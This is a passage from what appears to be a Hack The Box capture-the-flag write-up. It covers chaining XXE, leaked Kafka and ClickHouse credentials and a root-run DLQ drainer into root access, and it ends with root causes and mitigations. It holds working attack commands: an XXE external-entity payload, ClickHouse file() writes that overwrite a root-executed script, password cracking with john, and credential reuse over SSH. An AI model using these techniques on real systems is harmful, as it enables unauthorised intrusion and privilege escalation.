As martin_cole, \`ls -ld /var/lib/clickhouse /var/lib/clickhouse/user_files\` showed \`/var/lib/clickhouse\` mode 700 and owned by clickhouse, and direct access to user_files returned Permission denied. However, ClickHouse executes its file() table function inside the ClickHouse server process. The \`default\` SQL user had the FILE privilege, and relative file paths such as \`aidx_quarantine.py\` resolved inside the server’s allowed user_files area. The SQL caller did not need ordinary Linux directory traversal rights to make the server perform the file operation.

### 10.5 Test and verify controlled file writes
```
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "INSERT INTO FUNCTION file('root_escalation_probe.txt', 'TabSeparated', 'probe String') SELECT 'probe'"  
  
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "INSERT INTO FUNCTION file('root_escalation_probe.txt', 'TabSeparated', 'probe String') SELECT 'overwrite-test' SETTINGS engine_file_truncate_on_insert=1"  
  
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "SELECT \* FROM file('root_escalation_probe.txt', 'LineAsString', 'line String')"```
```

The first two commands returned without error. The read-back returned \`overwrite-test\`, confirming that the second insertion plus engine_file_truncate_on_insert=1 replaced the test file contents. This harmless test validated the behavior before touching the formatter path.

### 10.6 Back up the formatter using ClickHouse

```
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "INSERT INTO FUNCTION file('aidx_quarantine.py.bak', 'LineAsString', 'line String') SELECT line FROM file('aidx_quarantine.py', 'LineAsString', 'line String') SETTINGS engine_file_truncate_on_insert=1"
```

The backup was verified by reading its first eight lines, then comparing line counts: original 26, backup 26. This is an important operational checkpoint because replacing a root-executed formatter without preserving it would unnecessarily damage the lab service and would remove the easiest rollback option.

### 10.7 Replace the formatter with a root-context file-read test

The replacement formatter was written with INSERT INTO FUNCTION file(...), using arrayJoin() to emit one line per row and engine_file_truncate_on_insert=1. Its logic attempted to read /root/root.txt, write the contents to /tmp/root_flag_from_drainer.txt, and chmod the result 0644. If the read failed, it wrote the exception to /tmp/root_flag_from_drainer.err. The command returned without error, and a subsequent SELECT from file() showed the replacement contents.

```
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' --query "  
INSERT INTO FUNCTION file('aidx_quarantine.py', 'LineAsString', 'line String')  
SELECT arrayJoin(\[  
'#!/usr/bin/env python3',  
'import os',  
'try:',  
' with open("/root/root.txt", "r") as src:',  
' data = src.read()',  
' with open("/tmp/root_flag_from_drainer.txt", "w") as dst:',  
' dst.write(data)',  
' os.chmod("/tmp/root_flag_from_drainer.txt", 0o644)',  
'except Exception as exc:',  
' with open("/tmp/root_flag_from_drainer.err", "w") as dst:',' dst.write(repr(exc))',  
' os.chmod("/tmp/root_flag_from_drainer.err", 0o644)'  
\]) SETTINGS engine_file_truncate_on_insert=1"
```

<table>
<colgroup>
<col style="width: 100%" />
</colgroup>
<thead>
<tr class="header">
<th><p><strong>Key trust-boundary failure</strong></p>
<p>The ClickHouse SQL identity could write a Python source file that a timer-triggered, root-owned service later executed. The SQL account did not need direct filesystem access to /var/lib/clickhouse; the ClickHouse server acted as the write primitive, and systemd supplied the root execution context.</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

### 10.8 Trigger an actual DLQ message

The first attempted trigger body, \`\<invalid\`, returned HTTP 422 with \`reason=missing_parameters\` and was rejected by the ingestion API before queueing. That branch could not reach Kafka or the drainer. The next request used a complete AIDX envelope with valid required structure and an external entity referencing \`/proc/self/cmdline\`. The API returned 202. On downstream expansion, NUL bytes in cmdline are invalid XML, so the parser emits a malformed_xml rejection and the message reaches the DLQ. The timer then consumes it and executes the replacement formatter.

```
curl -i --max-time 10 \\  
http://127.0.0.1:8081/feeds/aidx \\  
-H 'Content-Type: application/xml' \\  
--data-binary @- \<\<'XML'  
\<?xml version="1.0"?\>  
\<!DOCTYPE IATA_AIDX_FlightLegNotifRQ \[  
\<!ENTITY probe SYSTEM "file:///proc/self/cmdline"\>  
\]\>  
\<IATA_AIDX_FlightLegNotifRQ  
xmlns="http://www.iata.org/IATA/2007/00"  
Version="22.1"  
TimeStamp="2026-10-19T16:30:00Z"  
TransactionIdentifier="tx-dlq-trigger-043"  
TransactionStatusCode="Update"\>  
\<Originator CompanyShortName="TEST" TravelSector="A" Code="XX" CodeContext="3"/\>  
\<FlightLeg\>  
\<LegIdentifier\>  
\<Airline CodeContext="3"\>XX\</Airline\>  
\<FlightNumber\>961\</FlightNumber\>  
\<DepartureAirport CodeContext="3"\>AAA\</DepartureAirport\>  
\<ArrivalAirport CodeContext="3"\>BBB\</ArrivalAirport\>  
\<OriginDate\>2026-10-19\</OriginDate\>  
\<RepeatNumber CurrentInd="true"\>1\</RepeatNumber\>  
\</LegIdentifier\>  
\<LegData\>\<RemarkFreeText\>&probe;\</RemarkFreeText\>\</LegData\>  
\</FlightLeg\>  
\</IATA_AIDX_FlightLegNotifRQ\>  
XML
```

The full envelope returned 202 Accepted and identified aidx.flightleg.raw.v1. Shortly after, a shell listing showed \`/tmp/root_flag_from_drainer.txt\` owned by root, size 33 bytes. That file’s existence was the execution evidence; the HTTP 202 by itself was not.

### 10.9 Capture root flag

```
cat /tmp/root_flag_from_drainer.txt
```

<table>
<colgroup>
<col style="width: 100%" />
</colgroup>
<thead>
<tr class="header">
<th><p><strong>Root flag</strong></p>
<p>[REDACTED ROOT FLAG]</p></th>
</tr>
</thead>
<tbody>
</tbody>
</table>

## 11. Failure-to-next-option decision log

This section consolidates the branches where an apparent failure mattered. The useful pattern was to identify what the error actually disproved, then choose the smallest next test.

| **Failed / inconclusive step**                                   | **What the result really meant**                                                                | **Why the next option was chosen**                                                                                     |
| ---------------------------------------------------------------- | ----------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------- |
| External heapdump download timed out or yielded a partial file.  | Network transfer was unreliable; not proof that the endpoint was unusable.                      | After SSH access, fetch from 127.0.0.1 and verify exact size/type.                                                     |
| /actuator/env returned 404.                                      | That Actuator endpoint was not exposed.                                                         | Try the exposed heapdump endpoint and then search for application configuration.                                       |
| Port 8123 could not connect.                                     | The usual ClickHouse HTTP port was not externally bound.                                        | Use db.htb-airport.htb on nginx port 80; /ping and SELECT 1 confirmed it worked.                                       |
| Large ClickHouse event read timed out.                           | Query/HTTP retrieval path was unstable, not necessarily a large row.                            | Use count, length, position, substring; small slices consistently exposed needed text.                                 |
| svc_events password failed for SSH.                              | Database principal and Linux account were not interchangeable.                                  | Recover the Kafka SASL credential from server.properties, then authenticate with it.                                   |
| First group membership probe returned a large JSON row poorly.   | Raw event output was inconvenient; count and small substrings were reliable.                    | Locate \`1002:\` or \`system.slice\` positions and retrieve small slices.                                              |
| SSRF attempts to local ports produced no parsed rows.            | The tests were inconclusive, likely because the downstream message did not parse into an event. | Do not build the final path around these results; return to proven XXE file reads.                                     |
| Direct ~/.ssh/id_rsa or user.txt XXE read denied.                | The parser process ran under svc-infra and respected filesystem permissions.                    | Use Kafka identity data to obtain martin_cole credentials and then read user.txt as its owner/group.                   |
| sudo -l denied.                                                  | svc-infra was not authorized for sudo.                                                          | Enumerate SUID, capabilities, cron, and systemd service paths.                                                         |
| SUID list contained only standard utilities.                     | No obvious custom SUID binary appeared.                                                         | Check file capabilities and custom services, while avoiding assumptions based only on capabilities.                    |
| ClickHouse \`version\` subcommand displayed help.                | CLI syntax was wrong, not evidence that ClickHouse was broken.                                  | Use \`clickhouse local --query "SELECT version()"\`.                                                                   |
| Cron files looked standard.                                      | No obvious custom cron entry was visible.                                                       | Inspect custom systemd units and timers.                                                                               |
| sysmon files returned Permission denied.                         | /opt/sysmon was root-owned mode 700.                                                            | Stop following that branch and inspect other readable services.                                                        |
| Direct ClickHouse user_files listing returned Permission denied. | Linux account could not traverse the data directory.                                            | Use the SQL FILE function after authenticating as ClickHouse default, which runs the operation inside ClickHouse.      |
| ClickHouse FILE write/read as svc_events was denied.             | The service account lacked WRITE ON FILE / READ ON FILE.                                        | Read \`SHOW GRANTS\` for default, then validate with harmless test-file write/read.                                    |
| Malformed body \`\<invalid\` returned HTTP 422.                  | It failed API-level structural validation and was never queued.                                 | Use a complete valid AIDX envelope, then trigger a downstream XML parsing failure with a NUL-containing entity source. |
| No root output file immediately after script replacement.        | The formatter was in place but had not yet been observed executing.                             | Verify file contents, queue a message that reaches DLQ, then check the result file.                                    |

## 12. Consolidated findings, credentials, and flags

### 12.1 Credentials observed during the path

These are sensitive lab artifacts. Their presence is reported for reproducibility; do not reuse them outside this HTB target.

| **Account / artifact**                           | **Recovered value**                                                             | **Source and validation status**                                                                                |
| ------------------------------------------------ | ------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------- |
| ClickHouse svc_events / datasource               | [REDACTED LAB PASSWORD]                                                         | From heap dump DataSourceConfig. Confirmed for ClickHouse HTTP; failed as SSH password.                         |
| Kafka SASL principal svc_infra / Linux svc-infra | [REDACTED LAB PASSWORD]                                                         | From server.properties JAAS configuration. Confirmed for SSH as svc-infra and SASL connection to port 9094.     |
| Deborah Hernandez identity record                | [REDACTED LAB PASSWORD]                                                         | Plaintext in aidx.identity.json.v1. Exposed but not used or validated during the path.                          |
| Martin Cole                                      | bcrypt hash \`\$2b\$12\$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y\` | Identity topic. Cracked with John and rockyou; recovered password \`[REDACTED LAB PASSWORD]\` validated by SSH. |
| ClickHouse default                               | [REDACTED LAB PASSWORD]                                                         | Leaked in backed-up ClickHouse parser error log. Confirmed by \`SELECT currentUser(), version()\` as default.   |

### 12.2 Relevant identity and process facts

| **Item**               | **Observed value**                                                    | **Why it mattered**                                                          |
| ---------------------- | --------------------------------------------------------------------- | ---------------------------------------------------------------------------- |
| Linux user svc-infra   | UID 1000; GID 1000; groups users.                                     | Initial shell after config credential recovery.                              |
| Linux user martin_cole | UID 1001; GID 1001; groups users.                                     | Owns backups and can read ~/user.txt through group permission.               |
| Parser service         | aidx-parser.service; User=svc-infra.                                  | Process that expands external XML entities.                                  |
| Kafka service          | kafka.service; Group=svc-infra; SupplementaryGroups=kafka-data.       | Its config exposed SASL credentials and listener endpoints.                  |
| Kafka listener         | PLAINTEXT 127.0.0.1:9092; SASL_PLAINTEXT 127.0.0.1:9094.              | Authenticated listener exposed identity topic.                               |
| DLQ service            | aidx-dlq-drainer.service; User=root; triggered by timer every ~2 min. | Executes FORMATTER as root on incoming DLQ message.                          |
| Formatter              | /var/lib/clickhouse/user_files/aidx_quarantine.py.                    | Writable with privileged ClickHouse FILE function; executed by root drainer. |

### 12.3 Flags

| **Privilege level** | **Flag**             | **Evidence command**                                    |
| ------------------- | -------------------- | ------------------------------------------------------- |
| User                | [REDACTED USER FLAG] | \`cat ~/user.txt\` as martin_cole.                      |
| Root                | [REDACTED ROOT FLAG] | \`cat /tmp/root_flag_from_drainer.txt\` as martin_cole. |

## 13. Cleanup notes and defensive recommendations

### 13.1 Lab cleanup / restore the formatter

The successful exploit replaced \`/var/lib/clickhouse/user_files/aidx_quarantine.py\` via the ClickHouse FILE function and created \`aidx_quarantine.py.bak\` as a backup. On a disposable HTB instance, cleanup is optional once the root flag is captured. If restoring service behavior is desired, write the backup contents back to the original filename and verify the resulting source. Keep the backup until the restored file has been checked.

```
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "INSERT INTO FUNCTION file('aidx_quarantine.py', 'LineAsString', 'line String') SELECT line FROM file('aidx_quarantine.py.bak', 'LineAsString', 'line String') SETTINGS engine_file_truncate_on_insert=1"  
  
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' \\  
--query "SELECT \* FROM file('aidx_quarantine.py', 'LineAsString', 'line String') LIMIT 8"
```

The temporary files \`/tmp/root_flag_from_drainer.txt\`, \`/tmp/root_flag_from_drainer.err\`, and the marker file \`root_escalation_probe.txt\` were lab artifacts. Do not delete or alter production files on systems outside this authorized challenge.

### 13.2 Root causes

- XML parser configuration enabled DTDs and external entity expansion, allowing local file reads and creating a controlled way to produce downstream parse errors.

- Kafka SASL credentials were stored in a service configuration file readable through the XXE primitive and were reusable for SSH as svc-infra.

- Kafka identity topic exposed a plaintext password record and a weakly crackable bcrypt password hash to a principal accessible with recovered credentials.

- Sensitive administrative credentials were written into a ClickHouse error log and then preserved in a Kopia snapshot accessible to a lower-privilege user.

- ClickHouse default had excessive privileges including FILE; the SQL server was allowed to write a Python file from a directory referenced by a root-run service.

- The root DLQ drainer executed an external formatter without integrity verification, ownership/permission isolation from ClickHouse file-writing, or an unprivileged service boundary.

### 13.3 Recommended mitigations

| **Area**              | **Recommendation**                                                                                                                                                                                                                                                |
| --------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| XML parser            | Disable DTD loading and external entity resolution. For lxml, use a parser configuration that does not load DTDs, does not resolve entities, and disallows network access. Validate schemas only from trusted local sources.                                      |
| Ingest pipeline       | Treat HTTP 202 as queue acceptance, not parser success. Add safe rejection handling, input-size limits, strict schema validation, and monitoring for repeated malformed XML / entity declarations.                                                                |
| Secrets               | Rotate credentials exposed in service files and logs. Do not share a secret between a Kafka principal and a Linux login. Use a secret store or narrowly permissioned environment file and ensure sensitive configuration is not readable by lower-trust services. |
| Kafka                 | Use least-privilege topic and consumer-group ACLs. Avoid plaintext SASL where TLS can be deployed. Review identity-topic contents and remove plaintext passwords; store salted adaptive hashes and enforce strong passwords.                                      |
| Identity topic        | Restrict read permissions and audit topic contents for credential material. Avoid embedding passwords in event streams.                                                                                                                                           |
| ClickHouse            | Remove FILE and other external source privileges from application-facing accounts unless required. Separate administrators from application readers/writers; avoid broad \`WITH GRANT OPTION\` where not needed.                                                  |
| ClickHouse user_files | Treat user_files as an executable input boundary if any service runs scripts from it. Do not allow SQL identities to alter files that privileged services execute.                                                                                                |
| DLQ drainer           | Run as a dedicated unprivileged service account. Make formatter code root-owned and not writable through ClickHouse FILE. Consider packaging the formatter with the service; verify file owner, mode, hash, or signature before execution.                        |
| Systemd               | Use the least privilege service user, ProtectSystem, ProtectHome, PrivateTmp, NoNewPrivileges, and constrained ReadWritePaths. Avoid root where only file ingestion/metadata parsing is needed.                                                                   |
| Logs and backups      | Sanitize credentials from SQL errors, restrict log read access, encrypt backups, and enforce role separation for backup readers. Keep audit trails for administrative statements.                                                                                 |
| Actuator              | Disable heapdump in production or put it behind strict authentication, authorization, and network restrictions. Treat heap dumps as sensitive because they can contain credentials and tokens.                                                                    |

## Appendix A — Key commands and payload references

This appendix groups the core commands by phase. Exact command options shown here reflect the successful session commands. Long XML payloads are represented by the canonical structure in Section 4.3 and the working DLQ trigger in Section 10.8.

### A.1 Database HTTP query template

```
curl -sS --max-time 10 \\  
--resolve db.htb-airport.htb:80:TARGET_IP \\  
-u 'svc_events:[REDACTED LAB PASSWORD]' \\  
--data-binary "SELECT count() FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039'" \\  
http://db.htb-airport.htb/
```

### A.2 Incremental event retrieval pattern

```
SELECT count() FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039';  
SELECT length(event) FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039';  
SELECT position(event, '1002:') FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039';  
SELECT substring(event, 1539, 70) FROM partner_feed.flightleg_json WHERE transaction_id = 'tx-xxe-groups-039';
```

### A.3 Credentials and account validation

```
ssh svc-infra@TARGET_IP  
\# Password: [REDACTED LAB PASSWORD]  
  
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt /tmp/martin.hash  
\# Recovered: [REDACTED LAB PASSWORD]  
  
ssh martin_cole@TARGET_IP  
\# Password: [REDACTED LAB PASSWORD]  
  
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' --query 'SHOW GRANTS'
```

### A.4 Kopia commands

```
kopia repository status  
kopia snapshot list  
kopia ls kc43a7ec76aeac204b305df2b777304d1  
kopia ls -l kc43a7ec76aeac204b305df2b777304d1  
kopia show kc43a7ec76aeac204b305df2b777304d1/clickhouse-server.err.log \| tail -n 60
```

### A.5 Root-drainer evidence checks

```
cat /etc/systemd/system/aidx-dlq-drainer.service /etc/systemd/system/aidx-dlq-drainer.timer  
sed -n '1,240p' /opt/ops/dlq_drainer.py  
clickhouse-client --user default --password '[REDACTED LAB PASSWORD]' --query "SELECT \* FROM file('aidx_quarantine.py', 'LineAsString', 'line String') LIMIT 15"  
ls -l /tmp/root_flag_from_drainer.txt /tmp/root_flag_from_drainer.err 2\>/dev/null  
cat /tmp/root_flag_from_drainer.txt
```

## Appendix B — What was confirmed versus inferred

| **Statement**                                                     | **Confidence**                               | **Reason**                                                                                                                                                                             |
| ----------------------------------------------------------------- | -------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| AIDX parser has an XXE vulnerability.                             | Confirmed                                    | External entity contents appeared in stored parsed records; parser source explicitly enabled load_dtd and resolve_entities.                                                            |
| svc_events credential worked for ClickHouse but not SSH.          | Confirmed                                    | ClickHouse SELECT 1 and subsequent queries succeeded; SSH authentication attempts were denied.                                                                                         |
| Kafka password worked for svc-infra SSH.                          | Confirmed                                    | Interactive SSH login succeeded using the recovered Kafka SASL password.                                                                                                               |
| aidx.identity.json.v1 contained martin_cole bcrypt hash.          | Confirmed                                    | The record was displayed by the authenticated Kafka consumer.                                                                                                                          |
| [REDACTED LAB PASSWORD] was martin_cole password.                 | Confirmed                                    | John cracked the hash; SSH login as martin_cole succeeded.                                                                                                                             |
| Kopia backup contained ClickHouse error logs.                     | Confirmed                                    | Snapshot listing and \`kopia show\` displayed the logged ClickHouse error.                                                                                                             |
| [REDACTED LAB PASSWORD] was ClickHouse default password.          | Confirmed                                    | \`clickhouse-client\` authenticated as default and returned the current user and version.                                                                                              |
| ClickHouse FILE function could write into its user_files area.    | Confirmed                                    | Harmless test file could be written, overwritten, and read back; formatter backup was also readable.                                                                                   |
| The timer triggered the replacement formatter as root.            | Strongly supported / operationally confirmed | After a valid queued payload whose expansion generated malformed XML, \`/tmp/root_flag_from_drainer.txt\` appeared root-owned and contained 33 bytes, matching the intended code path. |
| The malformed \`\<invalid\` body would trigger DLQ.               | False; rejected at API layer                 | It returned 422 with missing_parameters, proving it was not enqueued. The full AIDX wrapper was required to reach downstream parsing.                                                  |
| The plaintext password in Deborah’s record led to the final path. | Not used                                     | It was exposed but was not tested or needed. The successful user path was Martin’s bcrypt hash.                                                                                        |

### Final takeaway

The decisive pivot was to stop treating each service as an isolated challenge. XXE exposed service configuration; configuration yielded Kafka credentials; Kafka revealed identity material; the user’s Kopia backup exposed a database admin credential; and that admin’s FILE privilege could alter code in the path of a recurring root execution. The failures were informative when interpreted narrowly: HTTP 202 meant queued, SQL timeouts called for narrower queries, “permission denied” described the process identity, and the API’s 422 response meant no message had reached the queue.
